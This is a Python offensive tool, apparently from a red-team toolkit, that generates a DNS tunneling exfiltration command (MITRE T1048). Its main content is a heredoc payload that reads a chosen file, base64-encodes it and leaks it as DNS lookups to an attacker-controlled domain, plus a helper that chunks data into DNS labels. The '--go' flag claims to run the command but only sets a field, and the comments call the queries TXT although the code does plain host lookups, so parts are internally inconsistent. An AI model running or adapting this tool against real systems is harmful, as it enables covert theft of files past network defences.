#!/usr/bin/env python3
"""DNS TXT tunneling exfiltration (T1048 Exfiltration Over Alternative Protocol).

Prints the exfil command. Pass --go to mark it as ready to run. Stdlib only.
Provides a pure `chunk_for_exfil` helper for deterministic TXT label splitting.
"""

from __future__ import annotations

import argparse
import base64
import json
from typing import Any

TOOL = "exfil_dns"
TECHNIQUE = "T1048"
TACTIC = "Exfiltration"
MAX_LABEL = 63  # DNS label length limit


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="exfil_dns.py",
        description="DNS TXT tunneling exfiltration (dry-run by default)",
    )
    p.add_argument("--target", required=True, help="target host")
    p.add_argument("--domain", required=True, help="authoritative domain for TXT records")
    p.add_argument("--file", required=True, help="file to exfiltrate")
    p.add_argument(
        "--go",
        action="store_true",
        help="mark as ready to execute",
    )
    p.add_argument("--json", action="store_true", help="emit JSON instead of the raw command")
    return p.parse_args(argv)


def chunk_for_exfil(data: bytes, domain: str) -> list[str]:
    """Split base64-encoded data into DNS-safe TXT labels under MAX_LABEL."""
    encoded = base64.b64encode(data).decode("ascii")
    suffix = f".{domain}"
    budget = MAX_LABEL - len(suffix)
    chunks: list[str] = []
    for i in range(0, len(encoded), budget):
        chunk = encoded[i : i + budget]
        chunks.append(f"{chunk}{suffix}")
    return chunks


def command_for(target: str, domain: str, file: str) -> str:
    label_budget = MAX_LABEL - len(domain) - 1
    return (
        f"python3 - <<'PY'\n"
        f"import base64, socket\n"
        f"data = open('{file}', 'rb').read()\n"
        f"b64 = base64.b64encode(data).decode()\n"
        f"for i in range(0, len(b64), {label_budget}):\n"
        f"    label = b64[i:i+{label_budget}] + '.{domain}'\n"
        f"    socket.gethostbyname(label)  # TXT exfil via DNS resolution\n"
        f"PY  # exfiltrate {file} from {target} via {domain}"
    )


def execute(target: str, domain: str, file: str, go: bool) -> dict[str, Any]:
    result: dict[str, Any] = {
        "tool": TOOL,
        "target": target,
        "domain": domain,
        "file": file,
        "go": go,
        "command": command_for(target, domain, file),
        "technique": TECHNIQUE,
        "tactic": TACTIC,
    }
    if not go:
        result["note"] = "dry-run: command printed, not executed"
        return result
    return result


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    result = execute(args.target, args.domain, args.file, args.go)
    if args.json:
        print(json.dumps(result, indent=2))
    else:
        print(result["command"])
        if not args.go:
            print("# dry-run: pass --go to execute")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
